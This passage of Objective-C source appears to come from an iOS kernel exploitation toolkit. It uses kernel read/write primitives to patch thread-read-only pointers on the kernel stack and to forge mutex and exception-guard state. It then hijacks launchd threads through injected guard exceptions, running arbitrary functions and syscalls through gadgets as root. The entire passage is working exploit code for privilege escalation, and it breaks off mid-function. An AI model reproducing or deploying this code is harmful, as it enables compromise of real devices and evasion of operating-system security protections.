        uint64_t frameSlot = KPRFindSpilledSlot(kstack, wantLr, report);
        uint64_t spilledRaw = 0, spilled = 0;
        if (frameSlot && KPRRead64(frameSlot, &spilledRaw)) {
            spilled = KPStripKernelPtr39(spilledRaw);
        }
        uint64_t reg = KPRReadPtr39(kstack + kKPRSavedX27Off);
        if (it == 0 || it == 9 || spilled == dummyTro || reg == dummyTro) {
            [report appendFormat:@"  install: stack it=%d kstack=0x%llx frameSlot=0x%llx spill=0x%llx x27saved=0x%llx wantTro=0x%llx\n",
             it, (unsigned long long)kstack, (unsigned long long)frameSlot,
             (unsigned long long)spilled, (unsigned long long)reg,
             (unsigned long long)dummyTro];
        }
        if (frameSlot && spilled == dummyTro) {
            slot = frameSlot;
            needle = YES;
        } else if (reg == dummyTro) {
            slot = kstack + kKPRSavedX27Off;
            needle = YES;
        }
    }

    if (!needle || !slot || !KPRWriteAllowed(slot, 8)) {
        [report appendString:@"  install: needle not found on kernel stack; will release cleanly\n"];
        goto cleanup;
    }

    BOOL patched = NO;
    if (targetTro > dummyTro && KPRWriteAllowed(slot, 8)) {
        if (krw_kmax64(slot, targetTro) == KRWStatusOK) {
            for (int p = 0; p < 4; p++) {
                uint64_t now = 0;
                if (KPRRead64(slot, &now) && now == targetTro) {
                    patched = YES;
                    break;
                }
                usleep(15000);
            }
        }
    }
    if (!patched) {
        patched = KPRWriteQwordExact(slot, targetTro);
    }
    uint64_t slotNow = 0;
    KPRRead64(slot, &slotNow);
    [report appendFormat:@"  install: slot patch r=%d slot=0x%llx now=0x%llx want=0x%llx\n",
     patched, (unsigned long long)slot, (unsigned long long)slotNow,
     (unsigned long long)targetTro];

    // Release with 0x40000000 (bit 30) so kick's lck_mtx_unlock takes wakeup path.
    BOOL relOK = NO;
    uint64_t relVal = (origMutexQ & 0xffffffff00000000ULL) | kKPRMutexReleaseFlag;
    for (int attempt = 0; attempt < 4 && !relOK; attempt++) {
        if (KPRWriteQwordExact(mutexDataAddr, relVal)) {
            uint64_t chk = 0;
            if (KPRRead64(mutexDataAddr, &chk) &&
                ((uint32_t)(chk & 0xffffffffULL) & kKPRMutexReleaseFlag)) {
                relOK = YES;
                fakeMutexSet = NO;
            }
        }
        if (!relOK) usleep(50000);
    }
    kern_return_t kick = thread_set_exception_ports(dummyPort, 0, exPort,
        kKPRExcBehavior, ARM_THREAD_STATE64);
    [report appendFormat:@"  install: release ok=%d kick kr=0x%x\n", relOK, kick];

    KPRExcMsg doneExc;
    for (int w = 0; w < 20 && !finished; w++) {
        if (KPRWaitException(callMon, &doneExc, 150)) {
            callParked = YES;
            uint64_t pcLow = doneExc.threadState.__pc & 0xffffffffULL;
            [report appendFormat:@"  install: callThread exit msg exc=%u code1=0x%llx code2=0x%llx pc=0x%llx lr=0x%llx sp=0x%llx flags=0x%x\n",
             doneExc.exception, (unsigned long long)doneExc.codeFirst,
             (unsigned long long)doneExc.codeSecond,
             (unsigned long long)doneExc.threadState.__pc,
             (unsigned long long)doneExc.threadState.__lr,
             (unsigned long long)doneExc.threadState.__sp,
             doneExc.threadState.__flags];
            if (doneExc.exception == EXC_BAD_ACCESS &&
                (doneExc.codeSecond == kKPRFakeLR || pcLow == (uint32_t)kKPRFakeLR)) {
                finished = YES;
            }
            break;
        }
        if (w == 5 || w == 11) {
            thread_set_exception_ports(dummyPort, 0, exPort,
                kKPRExcBehavior, ARM_THREAD_STATE64);
        }
    }

    uint64_t actionsPtr = KPRReadPtr39(targetTro + kKPRTROExcActionsOff);
    [report appendFormat:@"  install: target tro actions=0x%llx callFinished=%d\n",
     (unsigned long long)actionsPtr, finished];

    result = (patched && finished && slotNow == targetTro);

cleanup:
    ;
    // Resolve fake mutex ownership safely.
    uint64_t mNowQ = 0;
    BOOL mQOK = mutexDataAddr ? KPRRead64(mutexDataAddr, &mNowQ) : YES;
    BOOL mutexOwnerZero = mQOK && ((mNowQ & 0x0fffffffULL) == 0);

    if (fakeMutexSet && !mutexOwnerZero && mutexDataAddr) {
        if (callParked) {
            // Thread is parked on our exception port, not sleeping on the mutex.
            KPRWriteQwordExact(mutexDataAddr, 0);
        } else {
            uint64_t relVal2 = (origMutexQ & 0xffffffff00000000ULL) | kKPRMutexReleaseFlag;
            KPRWriteQwordExact(mutexDataAddr, relVal2);
            if (dummyPort) {
                thread_set_exception_ports(dummyPort, 0, exPort,
                    kKPRExcBehavior, ARM_THREAD_STATE64);
            }
        }
        fakeMutexSet = NO;
        if (KPRRead64(mutexDataAddr, &mNowQ)) {
            mutexOwnerZero = ((mNowQ & 0x0fffffffULL) == 0);
        }
    }

    if (callStarted && !callParked && !finished && !mutexOwnerZero) {
        // Give a running/sleeping syscall thread one short window to return.
        KPRExcMsg late;
        if (callMon && KPRWaitException(callMon, &late, 1500)) {
            callParked = YES;
        }
        if (KPRRead64(mutexDataAddr, &mNowQ)) {
            mutexOwnerZero = ((mNowQ & 0x0fffffffULL) == 0);
        }
    }

    BOOL callSafeToTerminate = (!callStarted ||
        (!replySent && callParked) || finished || (callParked && mutexOwnerZero));

    if (callPort != MACH_PORT_NULL) {
        if (callSafeToTerminate) {
            thread_terminate(callPort);
            KPRStartPortServerOnce(callMon, NO, NULL, 0);
        } else {
            unsafeKeepAlive = YES;
            result = NO;
            if (outUnsafe) *outUnsafe = YES;
            gKPRUnsafeInstall = YES;
            [report appendString:@"  install: WARN callThread retained alive (no terminate; server on callMon)\n"];
            KPRStartPortServerOnce(callMon, NO, NULL, 0);
        }
    }

    if (dummyPort != MACH_PORT_NULL && !unsafeKeepAlive && dummyThread) {
        uint64_t dm = 0;
        if (!KPRRead64(dummyThread + kKPRThreadMutexDataOff, &dm) ||
            (dm & 0x0fffffffULL) == 0) {
            thread_terminate(dummyPort);
        }
    }
    return result;
}

static BOOL KPRInjectGuard(KPRSession *s, NSMutableString *report) {
    uint64_t guardAddr = s->task + kKPRTaskExcGuardOff;
    uint64_t guardBase = guardAddr & ~7ULL;
    unsigned guardShift = (unsigned)((guardAddr & 7ULL) * 8ULL);
    uint64_t origGuardQ = 0;
    if (!KPRRead64(guardBase, &origGuardQ)) {
        [report appendString:@"  guard: task_exc_guard qword read failed\n"];
        return NO;
    }
    s->guardBase = guardBase;
    s->originalGuardWord = origGuardQ;

    uint32_t guard32 = (uint32_t)((origGuardQ >> guardShift) & 0xffffffffULL);
    uint32_t deliver = (guard32 & ~(kKPRMPCorpse | kKPRMPFatal)) | kKPRMPDeliver;
    uint64_t qmask = (0xffffffffULL << guardShift);
    uint64_t deliverQ = (origGuardQ & ~qmask) | ((uint64_t)deliver << guardShift);

    // Drop MP_CORPSE/MP_FATAL for the session window so launchd never spawns a
    // corpse fork or treats the injected guard as fatal. Restored in stop/cleanup.
    if (!KPRWriteQwordExact(guardBase, deliverQ)) {
        [report appendString:@"  guard: task_exc_guard write failed\n"];
        return NO;
    }

    uint64_t guardCode = (kKPRGuardTypeMachPort << 61) |
        (kKPRGuardExcInvalidRight << 32) | 0xf503ULL;
    uint64_t machInfo = ((uint64_t)kKPRExcGuard << 32) | (uint64_t)kKPROSReasonGuard;

    BOOL wc = KPRWriteQwordExact(s->thread + kKPRThreadExcCodeOff, guardCode);
    BOOL ws = KPRWriteQwordExact(s->thread + kKPRThreadExcSubcodeOff, 0);
    BOOL wo = KPRWriteQwordExact(s->thread + kKPRThreadExcOSReasonOff, machInfo);
    [report appendFormat:@"  guard: taskGuard orig=0x%llx new=0x%llx fields w=%d/%d/%d code=0x%llx\n",
     (unsigned long long)origGuardQ, (unsigned long long)deliverQ,
     wc, ws, wo, (unsigned long long)guardCode];
    if (!wc || !ws || !wo) {
        KPRWriteQwordExact(guardBase, origGuardQ);
        [report appendString:@"  guard: mach_exc field write failed (guard word restored)\n"];
        return NO;
    }

    uint64_t astAddr = s->thread + kKPRThreadASTOff;
    uint64_t astBase = astAddr & ~7ULL;
    unsigned astShift = (unsigned)((astAddr & 7ULL) * 8ULL);
    uint64_t astQ = 0;
    if (!KPRRead64(astBase, &astQ) || !KPRWriteAllowed(astBase, 8)) {
        KPRWriteQwordExact(guardBase, origGuardQ);
        return NO;
    }
    uint64_t astNq = astQ | ((uint64_t)kKPRASTMachException << astShift);
    int astR = krw_kmax64(astBase, astNq);

    BOOL kicked = NO;
    uint64_t cpuData = KPRReadKObjPtr(s->thread + kKPRThreadCPUDataOff);
    uint64_t pendBase = 0;
    for (int i = 0; i < 10 && !kicked; i++) {
        if (!cpuData) cpuData = KPRReadKObjPtr(s->thread + kKPRThreadCPUDataOff);
        uint64_t active = cpuData ? KPRReadKObjPtr(cpuData + 0x30) : 0;
        if (cpuData && active == s->thread) {
            uint64_t pendAddr = cpuData + 0x4c;
            pendBase = pendAddr & ~7ULL;
            unsigned pendShift = (unsigned)((pendAddr & 7ULL) * 8ULL);
            uint64_t pendQ = 0;
            if (KPRRead64(pendBase, &pendQ) && KPRWriteAllowed(pendBase, 8)) {
                uint64_t pendNq = pendQ | ((uint64_t)kKPRASTMachException << pendShift);
                int pr = krw_kmax64(pendBase, pendNq);
                kicked = (pr == KRWStatusOK);
            }
            break;
        }
        usleep(5000);
    }
    [report appendFormat:@"  guard: ast max r=%d cpu=0x%llx pendBase=0x%llx kicked=%d\n",
     astR, (unsigned long long)cpuData, (unsigned long long)pendBase, kicked];
    // After AST was attempted, always go to the exception wait; delivery on our
    // port is the authoritative success signal.
    return YES;
}

static void KPRNudgeLaunchdIPC(KPRSession *s) {
    if (!s || !s->thread || !s->exPort) return;
    uint64_t astAddr = s->thread + kKPRThreadASTOff;
    uint64_t astBase = astAddr & ~7ULL;
    unsigned shift = (unsigned)((astAddr & 7ULL) * 8ULL);
    KPRMaxSetBits(astBase, ((uint64_t)kKPRASTMachException << shift), NULL);
}

static void KPRDisarmPendingGuard(KPRSession *s, NSMutableString *report) {
    if (!s || !s->thread) return;
    // Clear thread->exc_os_reason (0x3b0) and code/subcode before restoring
    // task_exc_guard so any late wakeup cleanly skips mach_port_guard_ast.
    BOOL c0 = KPRWriteQwordExact(s->thread + kKPRThreadExcOSReasonOff, 0);
    BOOL c1 = KPRWriteQwordExact(s->thread + kKPRThreadExcCodeOff, 0);
    BOOL c2 = KPRWriteQwordExact(s->thread + kKPRThreadExcSubcodeOff, 0);
    BOOL g0 = YES;
    if (s->guardBase) {
        g0 = KPRWriteQwordExact(s->guardBase, s->originalGuardWord);
    }
    [report appendFormat:@"  disarm pending guard: reason=%d/%d/%d guard=%d\n", c0, c1, c2, g0];
}

static BOOL KPRWaitGuardException(KPRSession *s, KPRExcMsg *excOut,
                                  int totalTimeoutMs, BOOL nudgeLaunchd,
                                  NSMutableString *report, const char *tag) {
    int elapsed = 0;
    const int stepMs = 400;
    while (elapsed < totalTimeoutMs) {
        if (nudgeLaunchd && elapsed > 0) {
            KPRNudgeLaunchdIPC(s);
        }
        int chunk = (totalTimeoutMs - elapsed < stepMs) ? (totalTimeoutMs - elapsed) : stepMs;
        if (KPRWaitException(s->exPort, excOut, chunk)) {
            return YES;
        }
        elapsed += chunk;
    }
    // Final zero-timeout check before disarming.
    if (KPRWaitException(s->exPort, excOut, 0)) {
        return YES;
    }
    [report appendFormat:@"  [%s] guard exception timeout (%dms)\n", tag, totalTimeoutMs];
    return NO;
}

static BOOL KPRSessionStartWithWait(KPRSession *s, uint64_t thread, uint64_t tro,
                                    uint64_t task, uint64_t slide, uint64_t selfTask,
                                    mach_port_t existingPort, int waitTimeoutMs,
                                    BOOL nudgeLaunchd, NSMutableString *report,
                                    const char *tag) {
    memset(s, 0, sizeof(*s));
    s->thread = thread;
    s->tro = tro;
    s->task = task;

    if (!thread || !tro || !task || KPRTroForThread(thread) != tro) {
        [report appendFormat:@"  [%s] session pre-check failed\n", tag];
        return NO;
    }
    if (!KPRDisableUserJOP(thread, report)) {
        [report appendFormat:@"  [%s] disable_user_jop failed; aborting before guard\n", tag];
        return NO;
    }

    if (existingPort != MACH_PORT_NULL) {
        KPRPortSlot *slot = KPRFindOrAllocSlot(existingPort);
        KPRSlotPause(slot);
        KPRExcMsg stale;
        while (KPRWaitException(existingPort, &stale, 0)) {
            KPRSendReply(&stale, NULL, (uint32_t)KERN_FAILURE);
        }
        s->exPort = existingPort;
        [report appendFormat:@"  [%s] reusing installed exPort=0x%x on thr=0x%llx\n",
         tag, s->exPort, (unsigned long long)thread];
    } else {
        s->exPort = KPRCreateExceptionPort();
        if (!s->exPort) {
            [report appendFormat:@"  [%s] exception port create failed\n", tag];
            return NO;
        }
        BOOL unsafeInstall = NO;
        BOOL installed = KPRInstallActions(selfTask, thread, tro, slide, s->exPort,
                                           &unsafeInstall, report);
        [report appendFormat:@"  [%s] install result=%d unsafe=%d exPort=0x%x\n",
         tag, installed, unsafeInstall, s->exPort];
        if (!installed) {
            KPRSlotRetire(s->exPort);
            KPRSessionAttachServerOnce(s, NO, 0);
            return NO;
        }
        uint64_t actPtr = KPRReadKObjPtr(tro + kKPRTROExcActionsOff);
        KPRPortSlot *slot = KPRFindOrAllocSlot(s->exPort);
        if (slot) {
            pthread_mutex_lock(&slot->lock);
            slot->task = task;
            slot->thread = thread;
            slot->tro = tro;
            slot->actionsPtr = actPtr;
            pthread_mutex_unlock(&slot->lock);
        }
    }

    if (!KPRInjectGuard(s, report)) {
        KPRSlotRetire(s->exPort);
        KPRSessionAttachServerOnce(s, NO, 0);
        return NO;
    }

    [KPLog.shared appendFormat:@"[root] [%s] waiting first guard exception (%ds timeout)...",
     tag, (waitTimeoutMs + 999) / 1000];
    KPRExcMsg exc;
    if (!KPRWaitGuardException(s, &exc, waitTimeoutMs, nudgeLaunchd, report, tag)) {
        [KPLog.shared appendFormat:@"[root] [%s] SSW guard timeout (%dms), disarming\n", tag, waitTimeoutMs];
        KPRDisarmPendingGuard(s, report);
        KPRSlotRetire(s->exPort);
        KPRSessionAttachServerOnce(s, NO, 0);
        return NO;
    }
    if (exc.exception != EXC_GUARD) {
        [report appendFormat:@"  [%s] unexpected first exception=%u code0=0x%llx code1=0x%llx; declining\n",
         tag, exc.exception, (unsigned long long)exc.codeFirst,
         (unsigned long long)exc.codeSecond];
        KPRSendReply(&exc, NULL, (uint32_t)KERN_FAILURE);
        KPRDisarmPendingGuard(s, report);
        KPRSlotRetire(s->exPort);
        KPRSessionAttachServerOnce(s, NO, 0);
        return NO;
    }

    s->original = exc.threadState;
    s->haveOriginal = YES;
    s->pending = exc;
    s->havePending = YES;
    s->active = YES;
    [KPLog.shared appendFormat:@"[root] [%s] SSW ready exPort=0x%x thread=0x%llx\n", tag, s->exPort, (unsigned long long)thread];
    [report appendFormat:@"  [%s] session ready (guard held): exc=%u pc=0x%llx lr=0x%llx sp=0x%llx flags=0x%x\n",
     tag, exc.exception, (unsigned long long)exc.threadState.__pc,
     (unsigned long long)exc.threadState.__lr,
     (unsigned long long)exc.threadState.__sp, exc.threadState.__flags];
    return YES;
}

static BOOL KPRSessionStart(KPRSession *s, uint64_t thread, uint64_t tro,
                            uint64_t task, uint64_t slide, uint64_t selfTask,
                            NSMutableString *report, const char *tag) {
    return KPRSessionStartWithWait(s, thread, tro, task, slide, selfTask,
                                   MACH_PORT_NULL, 10000, NO, report, tag);
}

BOOL KPRLaunchdSessionStart(KPRSession *s, uint64_t launchdTask, uint64_t slide,
                            uint64_t selfTask, NSMutableString *report,
                            const char *tag, NSString * _Nullable *outVerdict,
                            NSString * _Nullable *outSummary) {
    memset(s, 0, sizeof(*s));
    if (!launchdTask || !selfTask) {
        if (outVerdict) *outVerdict = @"LAUNCHD_PROC_VALIDATION_FAIL";
        if (outSummary) *outSummary = @"launchd validation failed";
        return NO;
    }

    KPRThreadCandidate cands[16];
    memset(cands, 0, sizeof(cands));
    int nCands = 0;
    KPRPortSlot *reuseSlots[16];
    memset(reuseSlots, 0, sizeof(reuseSlots));

    uint64_t listHead = launchdTask + kKPRTaskThreadsOff;
    uint64_t firstThr = KPRReadKObjPtr(listHead);
    uint64_t curThr = firstThr;
    for (int i = 0; i < 16 && curThr && curThr != listHead; i++) {
        if (!KPIsKernelPtr39(curThr)) break;
        uint64_t tro = KPRTroForThread(curThr);
        if (!tro) break;
        uint64_t troTask = KPRReadKObjPtr(tro + kKPRTROTaskOff);
        if (troTask != launchdTask) break;

        KPRThreadCandidate c;
        memset(&c, 0, sizeof(c));
        c.thread = curThr;
        c.tro = tro;
        uint64_t optQ = 0;
        if (!KPRRead64(curThr + kKPRThreadOptionsOff, &optQ)) break;
        c.optionsQ = optQ;
        KPRRead32(curThr + kKPRThreadCtIDOff, &c.ctid);
        uint64_t rawAct = KPRReadKObjPtr(tro + kKPRTROExcActionsOff);
        c.actionsPtr = rawAct;
        BOOL slotsEmpty = YES;
        if (rawAct) {
            uint64_t p1 = 0, p12 = 0;
            BOOL r1 = KPRRead64(rawAct + 1 * 0x20, &p1);
            BOOL r12 = KPRRead64(rawAct + 12 * 0x20, &p12);
            slotsEmpty = r1 && r12 && p1 == 0 && p12 == 0;
        }
        KPRPortSlot *reusable = KPRFindReusableSlot(launchdTask, curThr, tro, rawAct);
        c.reusable = (reusable != NULL) && !(optQ & kKPRTHInMachException) && c.ctid != 0;
        c.clean = slotsEmpty && !(optQ & kKPRTHInMachException) && c.ctid != 0;
        [report appendFormat:@"  launchd thr[%d]=0x%llx tro=0x%llx ctid=%u opt=0x%llx act=0x%llx clean=%d reuse=%d\n",
         i, (unsigned long long)curThr, (unsigned long long)tro,
         c.ctid, (unsigned long long)optQ,
         (unsigned long long)c.actionsPtr, c.clean, c.reusable];
        if (nCands < 16) {
            reuseSlots[nCands] = reusable;
            cands[nCands++] = c;
        }

        uint64_t nextThr = KPRReadKObjPtr(curThr + kKPRThreadTaskChainOff);
        if (!nextThr || nextThr == curThr || nextThr == listHead || nextThr == firstThr) break;
        curThr = nextThr;
    }

    // Phase 1: try any previously installed, non-retired launchd exception slot.
    for (int i = 0; i < nCands; i++) {
        if (!cands[i].reusable || !reuseSlots[i]) continue;
        [report appendFormat:@"launchd reusing thread[%d]=0x%llx tro=0x%llx exPort=0x%x\n",
         i, (unsigned long long)cands[i].thread, (unsigned long long)cands[i].tro,
         reuseSlots[i]->port];
        if (KPRSessionStartWithWait(s, cands[i].thread, cands[i].tro, launchdTask,
                                    slide, selfTask, reuseSlots[i]->port,
                                    5000, YES, report, tag)) {
            return YES;
        }
    }

    // Phase 2: build ordered list of clean candidates (active opt first, thr[0] last).
    int order[16];
    int nOrder = 0;
    for (int i = 1; i < nCands; i++) {
        if (cands[i].clean && !(cands[i].optionsQ & 0x1000000ULL)) order[nOrder++] = i;
    }
    for (int i = 1; i < nCands; i++) {
        if (cands[i].clean && (cands[i].optionsQ & 0x1000000ULL)) order[nOrder++] = i;
    }
    if (nCands > 0 && cands[0].clean) {
        order[nOrder++] = 0;
    }

    if (nOrder == 0) {
        if (outVerdict) *outVerdict = @"NO_CLEAN_LAUNCHD_THREAD";
        if (outSummary) *outSummary = @"No clean launchd thread available";
        return NO;
    }

    int maxTry = nOrder < 4 ? nOrder : 4;
    for (int attempt = 0; attempt < maxTry; attempt++) {
        if (gKPRUnsafeInstall) break;
        int idx = order[attempt];
        [report appendFormat:@"launchd trying clean thread[%d]=0x%llx tro=0x%llx (attempt %d/%d)\n",
         idx, (unsigned long long)cands[idx].thread,
         (unsigned long long)cands[idx].tro, attempt + 1, maxTry];
        if (KPRSessionStartWithWait(s, cands[idx].thread, cands[idx].tro, launchdTask,
                                    slide, selfTask, MACH_PORT_NULL,
                                    5000, YES, report, tag)) {
            return YES;
        }
    }

    if (outVerdict) *outVerdict = @"LAUNCHD_SESSION_START_FAIL";
    if (outSummary) *outSummary = @"launchd session start failed";
    return NO;
}

BOOL KPRSessionCall(KPRSession *s, uint64_t fn, const uint64_t *args,
                    int nargs, const uint64_t *data19, int ndata,
                    int timeoutMs, uint64_t *retOut,
                    NSMutableString *report, const char *label) {
    if (retOut) *retOut = 0;
    if (!s || !s->exPort || !KPRIsFnVA(fn)) return NO;
    if (!s->havePending) {
        if (!KPRWaitException(s->exPort, &s->pending, timeoutMs)) {
            [report appendFormat:@"  [%s] call %s: no pending exception\n", s->thread ? "rc" : "rc", label];
            return NO;
        }
        s->havePending = YES;
    }

    // Clear TH_IN_MACH_EXCEPTION before replying so thread_set_state_allowed
    // does not take the cross-task fatal thread-set-state guard branch.
    if (!KPRClearInMachException(s->thread, 3)) {
        [report appendFormat:@"  call %s: cannot clear TH_IN_MACH_EXCEPTION; holding pending\n", label];
        return NO;
    }

    KPRThreadState64 st = s->pending.threadState;
    for (int i = 0; i < nargs && i < 8; i++) st.__x[i] = args[i];
    for (int i = 0; i < ndata && i < 10; i++) st.__x[19 + i] = data19[i];
    st.__pc = fn;
    st.__lr = kKPRFakeLR;
    st.__flags = 0x1;

    KPRExcMsg held = s->pending;
    if (!KPRSendReply(&held, &st, 0)) {
        [report appendFormat:@"  call %s: reply send failed\n", label];
        return NO;
    }
    s->havePending = NO;

    KPRExcMsg exc2;
    if (!KPRWaitException(s->exPort, &exc2, timeoutMs)) {
        [report appendFormat:@"  call %s: fn=0x%llx timeout waiting return (deferred restore will handle)\n",
         label, (unsigned long long)fn];
        return NO;
    }
    s->pending = exc2;
    s->havePending = YES;
    uint64_t r = exc2.threadState.__x[0];
    if (retOut) *retOut = r;
    uint64_t pcLow = exc2.threadState.__pc & 0xffffffffffULL;
    BOOL clean = (pcLow == kKPRFakeLR) || (exc2.codeSecond == kKPRFakeLR);
    [report appendFormat:@"  call %s: fn=0x%llx ret=0x%llx (int=%d) pc=0x%llx clean=%d\n",
     label, (unsigned long long)fn, (unsigned long long)r,
     (int)KPRRetInt32(r), (unsigned long long)exc2.threadState.__pc, clean];
    return YES;
}

BOOL KPRSessionCallQuiet(KPRSession *s, uint64_t fn, const uint64_t *args,
                         int nargs, const uint64_t *data19, int ndata,
                         uint64_t *retOut) {
    if (retOut) *retOut = 0;
    if (!s || !s->exPort || !KPRIsFnVA(fn)) return NO;
    if (!s->havePending) {
        if (!KPRWaitException(s->exPort, &s->pending, 6000)) return NO;
        s->havePending = YES;
    }
    if (!KPRClearInMachException(s->thread, 3)) return NO;

    KPRThreadState64 st = s->pending.threadState;
    for (int i = 0; i < nargs && i < 8; i++) st.__x[i] = args[i];
    for (int i = 0; i < ndata && i < 10; i++) st.__x[19 + i] = data19[i];
    st.__pc = fn;
    st.__lr = kKPRFakeLR;
    st.__flags = 0x1;

    KPRExcMsg held = s->pending;
    if (!KPRSendReply(&held, &st, 0)) return NO;
    s->havePending = NO;

    KPRExcMsg exc2;
    if (!KPRWaitException(s->exPort, &exc2, 6000)) return NO;
    s->pending = exc2;
    s->havePending = YES;
    if (retOut) *retOut = exc2.threadState.__x[0];
    uint64_t pcLow = exc2.threadState.__pc & 0xffffffffffULL;
    return (pcLow == kKPRFakeLR) || (exc2.codeSecond == kKPRFakeLR);
}

BOOL KPRPlantStringQuiet(KPRSession *s, uint64_t setjmpFn, uint64_t dstAddr,
                         const char *str) {
    if (!s || !setjmpFn || !dstAddr || !str) return NO;
    const char *p = str;
    size_t len = strlen(p) + 1;
    size_t offset = 0;
    while (offset < len) {
        uint64_t chunk[10];
        memset(chunk, 0, sizeof(chunk));
        size_t take = len - offset;
        if (take > kKPRSpillStride) take = kKPRSpillStride;
        memcpy(chunk, p + offset, take);
        uint64_t a1[1] = { dstAddr + offset };
        if (!KPRSessionCallQuiet(s, setjmpFn, a1, 1, chunk, 10, NULL)) {
            return NO;
        }
        offset += kKPRSpillStride;
    }
    return YES;
}

BOOL KPRSessionCallSvc(KPRSession *s, uint64_t svcRetGadget, uint64_t sysno,
                       const uint64_t *args, int nargs,
                       int timeoutMs, uint64_t *retOut, uint64_t *cpsrOut,
                       NSMutableString *report, const char *label) {
    if (retOut) *retOut = 0;
    if (cpsrOut) *cpsrOut = 0;
    if (!s || !s->exPort || !KPRIsFnVA(svcRetGadget)) return NO;
    if (!s->havePending) {
        if (!KPRWaitException(s->exPort, &s->pending, timeoutMs)) {
            [report appendFormat:@"  [svc] %s: no pending exception\n", label];
            return NO;
        }
        s->havePending = YES;
    }
    if (!KPRClearInMachException(s->thread, 3)) {
        [report appendFormat:@"  svc %s: cannot clear TH_IN_MACH_EXCEPTION; holding pending\n", label];
        return NO;
    }

    KPRThreadState64 st = s->pending.threadState;
    for (int i = 0; i < nargs && i < 8; i++) st.__x[i] = args[i];
    st.__x[16] = sysno;
    st.__pc = svcRetGadget;
    st.__lr = kKPRFakeLR;
    st.__flags = 0x1;

    KPRExcMsg held = s->pending;
    if (!KPRSendReply(&held, &st, 0)) {
        [report appendFormat:@"  svc %s: reply send failed\n", label];
        return NO;
    }
    s->havePending = NO;

    KPRExcMsg exc2;
    if (!KPRWaitException(s->exPort, &exc2, timeoutMs)) {
        [report appendFormat:@"  svc %s: sysno=%llu timeout waiting return (deferred restore will handle)\n",
         label, (unsigned long long)sysno];
        return NO;
    }
    s->pending = exc2;
    s->havePending = YES;
    uint64_t r = exc2.threadState.__x[0];
    uint32_t cp = exc2.threadState.__cpsr;
    if (retOut) *retOut = r;
    if (cpsrOut) *cpsrOut = cp;
    uint64_t pcLow = exc2.threadState.__pc & 0xffffffffffULL;
    BOOL clean = (pcLow == kKPRFakeLR) || (exc2.codeSecond == kKPRFakeLR);
    [report appendFormat:@"  svc %s: sysno=%llu ret=0x%llx (int=%d) cpsr=0x%x pc=0x%llx clean=%d\n",
     label, (unsigned long long)sysno, (unsigned long long)r,
     (int)KPRRetInt32(r), (unsigned)cp, (unsigned long long)exc2.threadState.__pc, clean];
    return YES;
}

BOOL KPRSessionStop(KPRSession *s, NSMutableString *report, const char *tag) {
    if (!s || !s->exPort) return NO;
    s->active = NO;
    if (!s->havePending) {
        if (KPRWaitException(s->exPort, &s->pending, 5000)) {
            s->havePending = YES;
        }
    }
    if (!s->havePending) {
        KPRDisarmPendingGuard(s, report);
        KPRSlotRetire(s->exPort);
        if (s->haveOriginal) {
            KPRSessionAttachServerOnce(s, YES, 60000);
        } else {
            KPRSessionAttachServerOnce(s, NO, 0);
        }
        [report appendFormat:@"  [%s] stop: no pending exception; deferred restore/server armed\n", tag];
        return NO;
    }

    BOOL guardRestored = YES;
    if (s->guardBase != 0) {
        uint64_t curG = 0;
        if (!KPRRead64(s->guardBase, &curG) || curG != s->originalGuardWord) {
            guardRestored = KPRWriteQwordExact(s->guardBase, s->originalGuardWord);
        }
    }
    BOOL cleared = KPRClearInMachException(s->thread, 3);
    BOOL restoreOK = NO;
    if (cleared) {
        BOOL sent = KPRSendReply(&s->pending, &s->original, 0);
        s->havePending = NO;
        KPRExcMsg rep;
        if (KPRWaitException(s->exPort, &rep, 350)) {
            [report appendFormat:@"  [%s] restore repeat exception=%u pc=0x%llx; declining to chain\n",
             tag, rep.exception, (unsigned long long)rep.threadState.__pc];
            KPRSendReply(&rep, NULL, (uint32_t)KERN_FAILURE);
            KPRSlotRetire(s->exPort);
            restoreOK = NO;
        } else {
            restoreOK = sent;
        }
    } else {
        KPRSendReply(&s->pending, NULL, (uint32_t)KERN_FAILURE);
        s->havePending = NO;
        KPRSlotRetire(s->exPort);
        restoreOK = NO;
    }
    [report appendFormat:@"  [%s] restore clean=%d guardRestored=%d pc=0x%llx\n",
     tag, restoreOK, guardRestored, (unsigned long long)s->original.__pc];
    KPRSessionAttachServerOnce(s, NO, 0);
    return restoreOK;
}

BOOL KPRLaunchdWorkerSessionStart(KPRSession *ws, uint64_t launchdTask,
                                  uint64_t slide, uint64_t selfTask,
                                  int64_t fnAdjust, NSString *scratchDir,
                                  NSMutableString *report, const char *tag,
                                  NSString * _Nullable *outVerdict,
                                  NSString * _Nullable *outSummary) {
    memset(ws, 0, sizeof(*ws));
    if (!launchdTask || !selfTask || !scratchDir.length) {
        if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_BAD_ARGS";
        if (outSummary) *outSummary = @"worker bad arguments";
        return NO;
    }

    uint64_t mallocFn = KPRTargetFn(KPRFnAddr("malloc"), fnAdjust);
    uint64_t freeFn = KPRTargetFn(KPRFnAddr("free"), fnAdjust);
    uint64_t setjmpFn = KPRTargetFn(KPRFnAddr("setjmp"), fnAdjust);
    if (!setjmpFn) setjmpFn = KPRTargetFn(KPRFnAddr("_setjmp"), fnAdjust);
    uint64_t openFn = KPRTargetFn(KPRFnAddr("open"), fnAdjust);
    uint64_t writeFn = KPRTargetFn(KPRFnAddr("write"), fnAdjust);
    uint64_t closeFn = KPRTargetFn(KPRFnAddr("close"), fnAdjust);
    uint64_t ptCreateSuspFn = KPRTargetFn(KPRFnAddr("pthread_create_suspended_np"), fnAdjust);
    uint64_t ptMachThrFn = KPRTargetFn(KPRFnAddr("pthread_mach_thread_np"), fnAdjust);
    uint64_t thrResumeFn = KPRTargetFn(KPRFnAddr("thread_resume"), fnAdjust);
    uint64_t thrTermFn = KPRTargetFn(KPRFnAddr("thread_terminate"), fnAdjust);
    uint64_t dlsymFn = KPRTargetFn(KPRFnAddr("dlsym"), fnAdjust);
    uint64_t strlenFn = KPRTargetFn(KPRFnAddr("strlen"), fnAdjust);
    uint64_t exitFn = KPRTargetFn(KPRFnAddr("pthread_exit"), fnAdjust);
    if (!mallocFn || !freeFn || !setjmpFn || !openFn || !writeFn || !closeFn ||
        !ptCreateSuspFn || !ptMachThrFn || !thrResumeFn ||
        !dlsymFn || !strlenFn || !exitFn) {
        if (outVerdict) *outVerdict = @"LAUNCHD_WORKER_SYM_FAIL";
        if (outSummary) *outSummary = @"worker symbol resolution failed";
        return NO;
    }

    KPRSession boot;
    memset(&boot, 0, sizeof(boot));
    NSString *bootTag = [NSString stringWithFormat:@"%s-boot", tag ? tag : "wrk"];
    if (!KPRLaunchdSessionStart(&boot, launchdTask, slide, selfTask, report,
